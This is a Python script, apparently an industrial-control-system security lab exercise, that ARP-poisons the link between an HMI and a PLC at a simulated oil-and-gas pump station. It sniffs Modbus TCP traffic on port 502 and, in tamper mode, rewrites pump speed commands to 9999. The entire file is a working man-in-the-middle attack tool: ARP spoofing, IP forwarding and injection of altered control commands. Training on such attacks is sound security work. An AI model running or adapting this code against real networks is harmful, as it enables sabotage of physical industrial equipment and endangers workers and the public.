#!/usr/bin/env python3
"""
Lab 5 — ARP Spoof + Modbus Intercept: Oil & Gas Pump Station
Positions attacker between HMI and PLC using ARP spoofing.
In tamper mode, intercepts speed commands and replaces them.

Run: python3 scripts/05_mitm.py
     python3 scripts/05_mitm.py --mode tamper
"""
import os, sys, time, argparse, threading
from colorama import Fore, Style, init
init(autoreset=True)

PLC_IP = os.getenv("PLC_IP", "192.168.2.10")
HMI_IP = os.getenv("HMI_IP", "192.168.2.20")

try:
    from scapy.all import (ARP, Ether, sendp, sniff, get_if_hwaddr,
                            IP, TCP, Raw, send, conf)
except ImportError:
    print("scapy required")
    sys.exit(1)

import struct, socket

stop_event = threading.Event()
intercepted = 0


def get_mac(ip):
    from scapy.all import srp
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip), timeout=2, verbose=False)
    if ans:
        return ans[0][1].hwsrc
    return None


def arp_poison(target_ip, spoof_ip, target_mac):
    pkt = Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    sendp(pkt, verbose=False)


def restore_arp(target_ip, target_mac, source_ip, source_mac):
    pkt = Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac,
                                       psrc=source_ip, hwsrc=source_mac)
    sendp(pkt, count=5, verbose=False)


def poison_loop(plc_mac, hmi_mac):
    while not stop_event.is_set():
        arp_poison(PLC_IP, HMI_IP, plc_mac)   # Tell PLC: HMI is at our MAC
        arp_poison(HMI_IP, PLC_IP, hmi_mac)   # Tell HMI: PLC is at our MAC
        time.sleep(1.5)


def tamper_speed(payload: bytes, mode: str) -> bytes:
    """If FC16 write targets HR10 or HR20, optionally replace the speed value."""
    global intercepted
    if len(payload) < 13:
        return payload
    tid, proto, length, uid, fc = struct.unpack(">HHHBB", payload[:8])
    if fc != 0x10:
        return payload
    start, count = struct.unpack(">HH", payload[8:12])
    if start not in (10, 20):
        return payload
    byte_count = payload[12]
    values = list(struct.unpack(f">{count}H", payload[13:13+byte_count]))
    intercepted += 1
    pump = "Pump1" if start == 10 else "Pump2"
    original_speed = values[0] if values else "?"
    if mode == "tamper":
        new_speed = 9999
        new_values = [new_speed] + values[1:]
        new_data = struct.pack(f">{count}H", *new_values)
        new_payload = payload[:13] + new_data
        print(f"  {Fore.RED}[TAMPER] {pump} speed {original_speed} → {new_speed}{Style.RESET_ALL}")
        return new_payload
    else:
        print(f"  {Fore.YELLOW}[INTERCEPT] {pump} speed write: {original_speed}{Style.RESET_ALL}")
        return payload


def packet_callback(mode):
    def handler(pkt):
        if pkt.haslayer(TCP) and pkt.haslayer(Raw):
            raw = bytes(pkt[Raw])
            new_raw = tamper_speed(raw, mode)
            if new_raw != raw:
                # Forward modified packet
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(1)
                    dst = PLC_IP if pkt[IP].dst == PLC_IP else HMI_IP
                    s.connect((dst, 502))
                    s.sendall(new_raw)
                    s.close()
                except Exception:
                    pass
    return handler


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--mode", choices=["monitor", "tamper"], default="monitor")
    parser.add_argument("--iface", default="eth0")
    args = parser.parse_args()

    print(f"\n{Fore.RED}{'='*62}")
    print(f"  ARP Spoof + Modbus MitM — {HMI_IP} ↔ {PLC_IP}")
    print(f"  Mode: {args.mode.upper()}")
    print(f"{'='*62}{Style.RESET_ALL}\n")

    # Enable IP forwarding
    with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
        f.write("1")
    print(f"{Fore.GREEN}[+] IP forwarding enabled{Style.RESET_ALL}")

    print(f"[*] Resolving MACs...")
    plc_mac = get_mac(PLC_IP)
    hmi_mac = get_mac(HMI_IP)
    my_mac  = get_if_hwaddr(args.iface)

    if not plc_mac or not hmi_mac:
        print(f"{Fore.RED}[!] Could not resolve MACs. Are PLC and HMI reachable?{Style.RESET_ALL}")
        sys.exit(1)

    print(f"  PLC {PLC_IP} → {plc_mac}")
    print(f"  HMI {HMI_IP} → {hmi_mac}")
    print(f"  Us  (attacker) → {my_mac}")

    # Start ARP poisoning thread
    poison_thread = threading.Thread(target=poison_loop, args=(plc_mac, hmi_mac), daemon=True)
    poison_thread.start()
    print(f"\n{Fore.RED}[*] ARP poisoning started — intercepting traffic...{Style.RESET_ALL}")
    print(f"  (Ctrl+C to stop and restore ARP tables)\n")

    try:
        sniff(
            iface=args.iface,
            filter=f"tcp and port 502",
            prn=packet_callback(args.mode),
            store=False,
            stop_filter=lambda p: stop_event.is_set()
        )
    except KeyboardInterrupt:
        pass
    finally:
        stop_event.set()
        print(f"\n{Fore.YELLOW}[*] Restoring ARP caches...{Style.RESET_ALL}")
        restore_arp(PLC_IP, plc_mac, HMI_IP, hmi_mac)
        restore_arp(HMI_IP, hmi_mac, PLC_IP, plc_mac)
        with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
            f.write("0")
        print(f"{Fore.GREEN}[+] Restored. Intercepted {intercepted} Modbus write(s).{Style.RESET_ALL}\n")


if __name__ == "__main__":
    main()
